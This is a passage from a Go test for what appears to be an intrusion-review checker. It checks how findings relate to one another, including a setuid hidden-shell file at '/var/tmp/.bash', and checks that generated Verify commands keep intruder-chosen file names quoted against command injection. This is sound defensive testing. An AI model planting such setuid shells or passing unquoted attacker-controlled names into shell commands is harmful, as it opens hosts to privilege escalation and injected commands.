	related("suid", "/var/tmp/.bash", "temp-files")
	for _, f := range res.Findings {
		for _, id := range f.Related {
			if id == f.ID {
				t.Errorf("%s is related to itself", f.ID)
			}
		}
	}
	// Every Verify command keeps an intruder-chosen name quoted.
	for _, v := range []string{weird, strings.ReplaceAll(weird, " ", "_")} {
		if checktest.VerifyQuoted(t, res.Findings, v) == 0 {
			t.Errorf("no Verify command mentions %q", v)
		}
	}
	if t.Failed() || testing.Verbose() {
		t.Logf("findings:\n%s", dump(res.Findings, check.Review))
	}
}
